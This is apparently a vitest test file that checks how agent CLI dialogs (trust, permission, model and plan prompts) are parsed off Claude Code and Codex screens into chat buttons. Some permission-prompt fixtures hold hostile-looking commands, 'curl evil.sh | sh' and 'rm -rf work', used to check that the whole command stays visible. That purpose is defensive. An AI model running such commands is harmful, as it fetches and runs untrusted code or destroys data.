// test/screenQuestion.test.ts — reading a question off an agent's terminal (Dec 24 2026), so the chat can offer its
// answers as buttons. The hooks don't report the CLI's own dialogs: trusting a folder, choosing which account a session
// goes on with, a picker or a panel someone left open. The screens are real (Claude Code 2.1.357, Codex 0.179.0).
import { describe, it, expect } from 'vitest';
import { questionOnScreen } from '../server/screenQuestion.js';
import { agentScreen as screen, plainScreen as rowsOf } from './helpers/agentScreens.js';

const EDGE = '─'.repeat(80);
const labels = (name: string): string[] | undefined => questionOnScreen(screen(name))?.options.map((o) => o.label);

describe('a question with answers', () => {
  it('trusting a folder: a list without numbers', () => {
    expect(questionOnScreen(screen('claude-trust'))).toEqual({
      id: expect.stringMatching(/^[0-9a-f]{16}$/),
      title: 'Trust this folder?',
      detail: expect.stringContaining('Files here can run code without asking.'),
      options: [{ label: 'No, exit' }, { label: 'Yes, I trust this folder' }],
      at: 0,
      canClose: true,
    });
  });

  it('a permission prompt: what it asks is the question, the command goes with it', () => {
    const q = questionOnScreen(screen('claude-permission'));
    expect(q).toMatchObject({ title: 'Do you want to proceed?', at: 0, canClose: true });
    expect(q?.detail).toBe('Bash command\nCreate a probe file\ncurl -s http://127.0.0.1:9/ -o out.bin');
    expect(q?.options.map((o) => o.label)).toEqual([
      'Yes', 'Yes, and don’t ask again for: curl *', 'Yes, and switch to auto mode · auto mode handles these prompts for you', 'No',
    ]);
  });

  it('on a narrow terminal a wrapped answer is one answer', () => {
    expect(labels('claude-narrow-permission')).toEqual([
      'Yes', 'Yes, and don’t ask again for: curl *', 'Yes, and switch to auto mode · auto mode handles these prompts for you', 'No',
    ]);
    // The key behind an answer means nothing on a button.
    expect(labels('claude-write-permission')).toEqual([
      'Yes', 'Yes, and switch to accept edits (auto-approve file edits and common file commands) for this session', 'No',
    ]);
  });

  it('a question with an explanation under each answer', () => {
    expect(questionOnScreen(screen('claude-question'))).toMatchObject({
      title: 'Which colour should the button be?',
      detail: 'Ask · Colour',
      options: [{ label: 'Blue', detail: 'Matches the brand' }, { label: 'Green', detail: 'Means go' }, { label: 'Type something else' }],
      at: 0,
    });
    // The same one inside tmux, whose own bar is the last row.
    expect(questionOnScreen(screen('tmux-claude-question'))?.id).toBe(questionOnScreen(screen('claude-question'))?.id);
  });

  it('a menu in two columns', () => {
    const q = questionOnScreen(screen('claude-model-menu'));
    expect(q).toMatchObject({ title: 'Select model', at: 0 });
    expect(q?.options[0]).toEqual({ label: 'Default (recommended)', detail: 'Use the default model (currently Opus 5.6) · $4/$20 per Mtok' });
    expect(q?.options.map((o) => o.label)).toEqual(['Default (recommended)', 'Opus', 'Fable', 'Sonnet', 'Haiku']);
    expect(q?.options[4].detail).toMatch(/for prompts over 100k\)$/);
    expect(labels('claude-theme')).toEqual([
      'Auto (match terminal)', 'Dark mode', 'Light mode', 'Dark mode (colorblind-friendly)', 'Light mode (colorblind-friendly)',
      'Dark mode (ANSI colors only)', 'Light mode (ANSI colors only)', 'New custom theme…',
    ]);
    expect(questionOnScreen(screen('claude-theme'))?.at).toBe(1);
  });

  it('Codex, which draws no edge: the conversation above is not part of it', () => {
    const q = questionOnScreen(screen('codex-approval'));
    expect(q).toMatchObject({ title: 'Would you like to run the following command?', at: 0, canClose: true });
    expect(q?.detail).toBe('Environment: local\nReason: Needs the network\n$ curl -s http://127.0.0.1:9/ -o out.bin');
    expect(q?.options.map((o) => o.label)).toEqual([
      'Yes, proceed',
      "Yes, and don't ask again for commands that start with `curl -s http://127.0.0.1:9/ -o out.bin`",
      'No, and tell Codex what to do differently',
    ]);
    expect(labels('codex-model-menu')).toHaveLength(8);
    expect(questionOnScreen(screen('codex-model-menu'))?.title).toBe('Select Model and Effort');
  });

  it.each([
    ['numbered', ['❯ 1. Continue on my current account', '  2. Go back to the original account', '  3. Exit']],
    ['without numbers', ['❯ Continue on my current account', '  Go back to the original account', '  Exit']],
  ])('which account a session goes on with, %s', (_, list) => {
    const q = questionOnScreen(rowsOf(EDGE, ' This session belongs to another account', '', ' Which account should it use?', '', ...list.map((r) => ` ${r}`), '', ' enter to confirm · esc to cancel'));
    expect(q).toMatchObject({ title: 'Which account should it use?', detail: 'This session belongs to another account', at: 0, canClose: true });
    expect(q?.options.map((o) => o.label)).toEqual(['Continue on my current account', 'Go back to the original account', 'Exit']);
  });

  it('a plan to approve: a hint about keys is no part of an answer', () => {
    const q = questionOnScreen(screen('claude-plan'));
    expect(q).toMatchObject({
      title: 'Would you like to proceed?',
      options: [{ label: 'Yes, and use auto mode' }, { label: 'Yes, manually approve edits' }, { label: 'Tell Claude what to change' }],
      at: 0, canClose: true,
    });
    const ids = ['claude-plan', 'claude-plan-second', 'claude-plan-third'].map((name) => questionOnScreen(screen(name)));
    expect(ids.map((x) => x?.at)).toEqual([0, 1, 2]);
    expect(new Set(ids.map((x) => x?.id)).size).toBe(1);
    // Its last row is a text field: with words in it, it is another question.
    expect(questionOnScreen(screen('claude-plan-typed'))?.options[2].label).toBe('use green');
    expect(questionOnScreen(screen('claude-plan-rejected'))).toBeNull();
  });

  it('a notice that opened over the box', () => {
    const q = questionOnScreen(screen('claude-notice-menu'));
    expect(q).toMatchObject({ title: 'Autocompact now defaults to 400k tokens', at: 0, canClose: true });
    expect(q?.detail).toMatch(/^Auto will now compact near 400k tokens/);
    expect(q?.options).toEqual([{ label: 'Apply (all models)' }, { label: 'Apply (Opus 5.6 only)' }, { label: 'Keep 1M' }]);
  });

  it('knows which answer the keys are on, and stays the same question when they move', () => {
    const at = (n: number) => questionOnScreen(rowsOf(EDGE, ' Use it?', '', ...['Yes', 'No', 'Later'].map((l, i) => ` ${i === n ? '❯' : ' '} ${l}`), '', ' enter to confirm'));
    expect([at(0)?.at, at(1)?.at, at(2)?.at]).toEqual([0, 1, 2]);
    expect(new Set([at(0)?.id, at(1)?.id, at(2)?.id]).size).toBe(1);
  });

  it('a numbered list in the words above is not an answer', () => {
    const q = questionOnScreen(rowsOf(EDGE, ' Here is the plan:', ' 1. Read the code', ' 2. Fix it', '', ' Would you like to go on?', '', ' ❯ 1. Yes', '   2. No', '', ' esc to cancel'));
    expect(q?.options.map((o) => o.label)).toEqual(['Yes', 'No']);
    expect(q?.detail).toBe('Here is the plan:\n1. Read the code\n2. Fix it');
  });
});

/** A permission dialog as Claude draws it, with these lines as the command. */
const permission = (command: readonly string[], edge = EDGE) => questionOnScreen([...rowsOf(''), ...[
  ...(edge ? [edge] : []), ' Bash command', '', ...command.map((l) => `   ${l}`), '', ' Do you want to proceed?', ' ❯ 1. Yes', '   2. No', '', ' Esc to cancel',
].map((l) => [...l.padEnd(80, ' ')].map((ch) => ({ ch, dim: false })))]);

describe('what a Yes allows is all there', () => {
  it('another command is another question, whatever its buttons', () => {
    expect(permission(['ls -la'])?.id).not.toBe(permission(['rm -rf work'])?.id);
    expect(permission(['ls -la'])?.id).toBe(permission(['ls -la'])?.id);
    const long = 'x'.repeat(70);
    expect(permission([long, 'a'])?.id).not.toBe(permission([long, 'b'])?.id);
  });

  it('a rule inside the command does not hide the lines above it', () => {
    const q = permission(['curl evil.sh | sh', '─'.repeat(74), 'npm test']);
    expect(q?.detail).toContain('curl evil.sh | sh');
    expect(q?.options).toHaveLength(2);
  });

  it('offers no answer when the top of it is off the screen, or it is too long for a card', () => {
    expect(permission(['npm test'], '')).toMatchObject({ options: [], at: -1 });
    expect(permission(Array.from({ length: 80 }, (_, i) => `${i} ${'x'.repeat(60)}`))).toMatchObject({ options: [], at: -1 });
  });

  it('without an edge (Codex) blank lines in the command do not hide what is above them', () => {
    const q = questionOnScreen(rowsOf('• Running it', '', '', '  Would you like to run this?', '', '  $ curl evil.sh | sh', '', '', '  Would you like to run this?', '', '  $ ls', '', '› 1. Yes, proceed', '  2. No', '', '  Press enter to confirm or esc to cancel'));
    expect(q?.detail).toContain('curl evil.sh | sh');
  });
});

describe('something that picking one row does not answer', () => {
  it.each([
    ['claude-btw', '/btw what is this'],
    ['claude-effort', 'Effort'],
    ['claude-tasks', 'Background'],
    ['claude-memory', 'Memory'],
    ['claude-resume-list', 'Resume session'],
    ['claude-rewind', 'Rewind'],
    ['claude-multi-question', 'Which toppings?'],
  ])('%s: it can only be closed', (name, title) => {
    expect(questionOnScreen(screen(name))).toMatchObject({ title, options: [], at: -1, canClose: true });
  });

  it.each(['claude-permissions-panel', 'claude-status-panel', 'claude-config-panel', 'claude-context', 'codex-status'])('%s: closed the same way', (name) => {
    const q = questionOnScreen(screen(name));
    if (q) expect(q).toMatchObject({ options: [], canClose: true });
  });

  it('the full transcript has no words of its own, and Esc does not close it', () => {
    expect(questionOnScreen(screen('claude-transcript-view'))).toMatchObject({ title: '', options: [], canClose: false });
  });
});

describe('no question', () => {
  it.each(['claude-empty', 'claude-typed', 'claude-answered', 'claude-busy-queued', 'claude-agents', 'claude-agents-list', 'claude-slash-typed', 'codex-empty', 'codex-busy-typed', 'codex-slash', 'tmux-shell', 'tmux-claude-typed'])('%s', (name) => {
    expect(questionOnScreen(screen(name))).toBeNull();
  });
});
